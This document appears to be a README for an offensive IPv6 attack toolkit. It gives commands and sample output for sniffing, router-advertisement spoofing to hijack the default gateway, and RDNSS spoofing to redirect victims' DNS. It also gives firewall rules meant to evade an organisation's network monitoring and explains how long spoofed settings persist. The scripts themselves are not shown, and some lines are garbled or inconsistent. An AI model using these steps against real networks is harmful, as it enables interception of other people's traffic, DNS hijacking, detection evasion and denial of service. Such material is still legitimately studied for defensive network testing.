**Sniffer functionality**

Command:
    ~:$ sudo python3 sniffer.py -i eth0 -t 500

In output:
    DHCPv6 Solicit – the client searches for a DHCPv6 server, which opens the possibility of its spoofing and sending malicious parameters (DNS, routes).
    Router Access Request (RS) – the device requests access to the RA, which means that it is vulnerable to RA spoofing and attacks through router settings.
    Neighbor Advertisement (NA) – participation in the NDP exchange allows for spoofing attacks and traffic interception.
    MLD Report – shows which multicast groups the client participates in, which helps to build the network topology and identify active devices.


**Injector functionality**

Injector require this commands to be executed on preporation steps to work propperly:
System settings:

    :~$ sudo ip link set dev eth0 promisc on
    :~$ sudo sysctl -w net.ipv6.conf.all.accept_ra=0
    :~$ sudo sysctl -w net.ipv6.conf.default.accept_ra=0
    :~$ sudo sysctl -w net.ipv6.conf.all.accept_redirects=0
    :~$ sudo modprobe nf_conntrack

During the spoofing atack your host can try to send ICMP redirection packets what possibly will be detected by organisation's network monitoring system. To exclude this possibility use this commands: 

    :~$ sudo sysctl -w net.ipv6.conf.all.accept_redirects=0
    :~$ sudo ip6tables -A INPUT -p ipv6-icmp --icmpv6-type redirect -j DROP
    :~$ sudo ip6tables -A OUTPUT -p ipv6-icmp --icmpv6-type redirect -j DROP

And rest of needed commands: 

    :~$ sudo sysctl -w fs.file-max=100000
    :~$ sudo sysctl -w net.core.somaxconn=65535
    :~$ sudo sysctl -w net.core.netdev_max_backlog=65536
    :~$ sudo sysctl -w net.ipv4.tcp_fin_timeout=15
    :~$ sudo sysctl -w net.ipv4.tcp_tw_reuse=1
    :~$ sudo sysctl -w net.ipv4.tcp_max_tw_buckets=65536

Also note the meaning of some of the commands:

    netdev_max_backlog: increase the queye for incomming packets;

    somaxconn: increase a length of tcp connection queye;

    tcp_tw_*: helping the system with faster TIME-WAIT sockets freeup;

    file-max: exclude the possibility of system's opened files memmory limit to be heated(if by example to much network connections will be logged);


example of execution:
    ~$ sudo python3 injector.py --interface eth0 --mac 00:50:00:00:01:00 --lifetime 300 --interval 5 --llip fe80:250:ff:fe00:100

args description:
    --interface - network interface which should send RA-packet;
    --mac - macaddress (specified in source channel address option);
    --llip - ipv6 local address which should be source of RA;
    --lifetime - lifetime of a router (Router Lifetime);
    --interval - interval between packages sending in seconds;
    --revert - rollback all changes;
    --routerlifetime=0 - allows an atacker to delete his address specified as default network gateway on attacked hosts


**RDNSS Spoofing**

RDNSS spoofing is especially effective in networks where: DHCPv6 is not used or disabled, RA packets are accepted without inspection, and DNS queries are not encrypted (no DoH/DoT). All an attacker needs to do is launch a fake RA with RDNSS enabled, and most modern devices will automatically use the fake DNS.

If you set the value too high (e.g. 1800 or 3600 seconds) and do not send the RA again, but simply terminate the script or log out:

The client will continue to use the spoofed DNS until the end of its lifetime;

If the DNS is no longer available (e.g. the attacker has turned off the machine), this will cause name resolution to fail;

In effect, this becomes an unintentional DoS attack.

If you need a temporary interception for 60 or 120 seconds, specify --lifetime 60or . --lifetime 120

If the fake is going to last a long time – support it by re-sending RA;

If you need to remove the record from the client, send the same RA with –lifetime 0 and it will remove the DNS from the cache.

:~$ sudo python3 rdnss_atack.py -i eth0 --llip fe80::20c:29ff:fef0:470d --dns fe80::20c:29ff:fef0:470d --lifetime 100 --interval 30
[+] Sending RDNSS RA on eth0
    Source LL IP: fe80::20c:29ff:fef0:470d
    DNS:          fe80::20c:29ff:fef0:470d
    Lifetime:     100s
    Interval:     30s


To remove atacker's host address from dns servers list on target machine you need to execute the rdnss atack script again with --lifetime 0:

sudo python3 rdnss.py -i eth0 --llip fe80::20c:29ff:fef0:470d --dns fe80::20c:29ff:fef0:470d --lifetime 0 --interval 5
[+] Sending RDNSS RA on eth0
    Source LL IP: fe80::20c:29ff:fef0:470d
    DNS:          fe80::20c:29ff:fef0:470d
    Lifetime:     0s
    Interval:     5s
